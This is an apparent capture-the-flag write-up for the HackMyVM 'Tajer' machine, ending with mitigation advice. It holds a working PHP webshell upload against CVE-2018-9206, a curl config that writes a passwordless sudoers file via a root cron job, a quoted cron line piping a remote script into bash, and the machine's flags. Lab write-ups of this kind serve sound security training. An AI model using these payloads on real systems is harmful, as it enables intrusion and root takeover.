---
layout: page
title: "Tajer - HackMyVM Writeup"
subtitle: "Complete walkthrough detailing a default-vhost 404 comment leaking a hidden WordPress vhost, CVE-2018-9206 anonymous upload RCE through the Tajer plugin, and a root cron curl -K config write to /etc/sudoers.d on Debian Linux"
permalink: /ctf/writeups/hackmyvm/tajer/
platform: hackmyvm
machine_name: "Tajer"
difficulty: Medium
os: Linux
---

## 🔍 Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Tajer" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Tajer</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge medium">MEDIUM</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Medium</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## 🗺 Attack Path Overview

```mermaid
graph TD
    A["Recon: nginx default vhost 404 comment admin@tajer.wordpress.hmv -> hidden vhost (WordPress 5.9.2 + Tajer 1.0.5)"] --> B["CVE-2018-9206: anonymous multipart POST to Blueimp server/php/index.php - www-data RCE"]
    B --> C["Decoys evaluated: kevin's password.wordpress.hmv cron + stale /opt/scripts/code .pyc - dead ends"]
    C --> D["/opt is 0777: rename /opt/kevin, plant a fake dir with input.txt -> curl.conf"]
    D --> E["Root cron runs /opt/scripts/curl.py: curl -o /tmp/result_<ts> -K input.txt as root"]
    E --> F["Inline -o consumes the first url; a dummy url absorbs it, the second url + output writes /etc/sudoers.d/wwwdata"]
    F --> G["sudo -n id -> uid=0(root); both flags read as root"]
```

> [!NOTE]
> This writeup details the complete attack path for the **Tajer** machine on the **HackMyVM** platform. Every stage was driven by an exclusive end-to-end Python solver (`hmv_tajer_solver.py`) with screenshots rendered from its evidence crate — no off-the-shelf exploit path was required. The "user" flag is root-only as well, so both flags flow through the sudoers drop and `sudo -n`.

---

## 🛰 Phase 1: Reconnaissance & Enumeration

### 1. Host Discovery & Port Scanning

```bash
nmap -sT -Pn -n -p- --max-rate 2500 -T4 --max-retries 1 -oN full_tcp.txt 192.168.100.43
nmap -sT -sV -sC -Pn -n -p22,80 -oN services_detailed.txt 192.168.100.43
```

#### Open Ports:
- **Port 22/tcp**: SSH - OpenSSH 8.4p1 Debian 5 (protocol 2.0)
- **Port 80/tcp**: HTTP - nginx 1.18.0, page title `Welcome to nginx!`

Only two services are exposed. The host goes by `tajer` (visible later in `sudo`'s "unable to resolve host" notice).

### 2. The Default Vhost 404 Leak

`GET /` on the IP returns the stock 612-byte nginx welcome page. A request for any non-existent path, however, returns a custom 204-byte 404 document from `/usr/share/nginx/html/404.html` carrying an HTML comment:

```html
<!-- mail me for more info admin@tajer.wordpress.hmv -->
```

That address hands over the hidden virtual host `tajer.wordpress.hmv`. With the vhost added to `/etc/hosts`, the 57,682-byte WordPress front page appears:

- **WordPress 5.9.2** (`?ver=5.9.2` on core assets), theme `twentytwentytwo`
- plugin **`tajer`** — its `readme.txt` identifies *Tajer 1.0.5*
- plugin assets served from `wp-content/plugins/tajer/...`

### 3. The Plugin's Blueimp Upload Handler

The Tajer plugin bundles a full **Blueimp jQuery-File-Upload** distribution, and its PHP handler answers with no authentication at all:

```
GET /wp-content/plugins/tajer/lib/jQuery-File-Upload-master/server/php/index.php
-> HTTP 200  {"files":[]}
```

That is **CVE-2018-9206**: the Blueimp upload handler lets anonymous clients write arbitrary files into `server/php/files/`, including `.php`, which the server then executes.

---

## ⚡ Phase 2: Foothold - CVE-2018-9206 Upload

**1.** Upload a PHP command shell with the multipart field name the handler expects (`files[]`) and the leaked vhost in the `Host` header:

```
POST /wp-content/plugins/tajer/lib/jQuery-File-Upload-master/server/php/index.php
Host: tajer.wordpress.hmv
Content-Type: multipart/form-data; boundary=...
field: files[]  filename=vq_shell.php
```

Payload `vq_shell.php` (77 bytes):

```php
<?php if(isset($_GET['c'])){system($_GET['c']);} else{echo 'vulnquest58';} ?>
```

The handler replies with the stored file descriptor:

```json
{"files":[{"name":"vq_shell.php","size":77,
 "url":"http://tajer.wordpress.hmv/wp-content/plugins/tajer/lib/jQuery-File-Upload-master/server/php/files/vq_shell.php",
 "deleteUrl":".../server/php/?file=vq_shell.php","deleteType":"DELETE"}]}
```

Two details matter: uploaded files are served directly from `server/php/files/<name>` (directory listing is 403), and the returned `deleteUrl` is wrong — it points at `server/php/?file=...` instead of `server/php/index.php?file=...`, so cleanup has to rebuild it.

**2.** Execute as `www-data`:

```bash
curl -s 'http://192.168.100.43/wp-content/plugins/tajer/lib/jQuery-File-Upload-master/server/php/files/vq_shell.php?c=id'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Decoys Evaluated and Discarded

Two artefacts look like an intended user pivot and are dead ends. kevin's crontab runs every minute:

```
* * * * * /usr/bin/bash -c '/usr/bin/bash < <(/usr/bin/curl -s http://password.wordpress.hmv/k3vin)'
```

but `password.wordpress.hmv` does not resolve on the target and no vhost serves it (the request lands on the default 404). `/opt/scripts/code` is a world-readable 886-byte stale `.pyc` that prints `PWN:` followed by its own base64 — the real logic sits beside it in `curl.py`, which `www-data` cannot read.

---

## 🔑 Phase 3: Privilege Escalation

### 1. Permissions Around `/opt`

From the `www-data` shell:

```
drwxrwxrwx 4 root  root  /opt
drwxrwx--- 2 root  kevin /opt/kevin          <- cron flag file lives here
drwxr-xr-x 2 root  root  /opt/scripts
-rw-r--r-- 1 root  root   886 code
-r-x------ 1 root  kevin  677 curl.py        <- not readable as www-data
```

`/opt/kevin` is `root:kevin` mode `0770`, so `www-data` cannot touch its contents — but `/opt` is `0777`, so `www-data` can **rename `/opt/kevin` itself** and recreate it.

### 2. The Root Cron Job and `curl.py`

Root's crontab:

```
* * * * * [ -f /opt/kevin/input.txt ] && /opt/scripts/curl.py
```

`curl.py`, recovered once root was obtained:

```python
with open('/opt/kevin/input.txt', 'r') as f:
    user_input = f.readline().strip()
ip = user_input
regex = "^((25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])\.){3}(25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])$"
check = bool(re.search(regex, ip))
if check:
    print("Invalid IP"); sys.exit(0)
if 'file' and 'FILE' in ip:
    print("Invalid Url"); sys.exit(0)
now = datetime.now().strftime('%H_%M_%S')
cmd = f"/bin/bash -c 'curl -o /tmp/result_{now} -K {ip}'"
os.system(cmd)
```

The only checks reject lines that **look like an IPv4 address** or contain the substring `FILE`. Everything else becomes `curl -K <line>` — the line is interpreted as a **curl config file path** written by the attacker and executed as root.

### 3. The `curl -K` File Write and the `-o` Quirk

A curl config accepts `url = "..."` and `output = "..."` entries. Written naively, the inline `-o /tmp/result_<ts>` binds to the **first** `url`, so a single `url` + `output` pair sends the copied file to `/tmp/result_...` instead of the sudoers directory.

The trick is a **dummy first URL** that absorbs the inline `-o`:

```
url = "file:///opt/ak"
url = "file:///opt/sudoers_txt"
output = "/etc/sudoers.d/wwwdata"
```

- the first `file://` transfer goes to `/tmp/result_<ts>` and is ignored;
- the second transfer is a plain `file://` copy whose destination is `output`, so root writes `/etc/sudoers.d/wwwdata` with the staged content.

### 4. Staging and Root

As `www-data`:

```bash
mv /opt/kevin /opt/kevin.bak && mkdir /opt/kevin
echo /opt/kevin/curl.conf > /opt/kevin/input.txt
# /opt/kevin/curl.conf   <- the three-line config above
# /opt/sudoers_txt       <- www-data ALL=(ALL) NOPASSWD: ALL
```

The next root cron tick finds `/opt/kevin/input.txt` and writes the drop:

```bash
sudo -n id
# uid=0(root) gid=0(root) groups=0(root)
```

The "user" flag `/home/kevin/user.txt` (`kevin:kevin 0400`) is not user-readable either, so both flags are read as root with the same primitive:

```bash
cat /home/kevin/user.txt
# 2f41c2d2a03ee247cb5e56ea9ffcc91b

cat /root/root.txt
# ad8058a084bee8a14a6f23efa52d39d0
```

### 5. Cleanup

The solver's cleanup reverts every change and verifies it:

- restore `/opt` (`/opt/kevin.bak` -> `/opt/kevin`, drop the fake directory);
- `sudo rm -f /etc/sudoers.d/wwwdata /tmp/result_*`, then confirm `sudo -n id` fails again (`RC=1`);
- delete the uploaded shell through the handler's real DELETE URL (`index.php?file=vq_shell.php` -> `{"vq_shell.php":true}`, then 404 on the file and `{"files":[]}` on the list endpoint).

---

## 🤖 Automated Exploitation

Two exclusive scripts reproduce the engagement:

- **`hmv_tajer_solver.py`** - IP-only chain: default-vhost 404 triage -> hidden vhost -> WordPress fingerprint -> Tajer plugin check -> CVE-2018-9206 upload -> `www-data` RCE -> `/opt` snapshot + root crontab + `curl.py` read -> fake `/opt/kevin` + curl config staging -> cron poll (up to ~100 s) -> `sudo -n id` -> both flags -> full cleanup in a `finally` block (exit `0` = success, `1` = recon failure, `2` = exploit failure). Artifacts land in `loot/`.
- **`tajer_shots.py`** - renders the seven evidence screenshots headlessly from those artifacts with selenium + ChromeDriver.

```bash
python tools/hmv_tajer_solver.py 192.168.100.43
# exit code 0 - www-data -> root -> both flags recovered, target restored
```

---

## 🎯 Key Takeaways & Mitigation

1. **Read the whole error page**: the vhost leak was an HTML comment inside a 404 body. Custom error documents and default-vhost responses should never carry internal addresses or hints.
2. **Vet bundled libraries**: the Tajer plugin shipped a vulnerable copy of Blueimp jQuery-File-Upload (CVE-2018-9206) with its PHP upload handler internet-facing. Remove server-side upload handlers from plugins, require authentication, and enforce extension allowlists.
3. **Never make a privileged directory's parent writable**: `/opt/kevin` was correctly `0770 root:kevin`, but a `0777 /opt` let `www-data` swap the directory itself. A privileged directory is only as protected as its parent chain.
4. **`curl -K` on attacker-controlled input is root file write**: the IPv4 regex and `FILE` substring check are not a sanitizer. Never pass attacker-influenced paths to `curl` config files, and run scheduled jobs under least privilege.
5. **Beware inline `-o` with `-K`**: the first URL in a curl config consumes the command-line output target. Attackers must account for it — defenders must assume any `curl -K` command can be turned into a file copy.
6. **Flags under root-only paths**: `/home/kevin/user.txt` was `0400 kevin`, forcing the root path for both flags — the sudoers drop was required, not optional.

---

*Writeup by: vulnquest58 | Date: 16 December 2026*
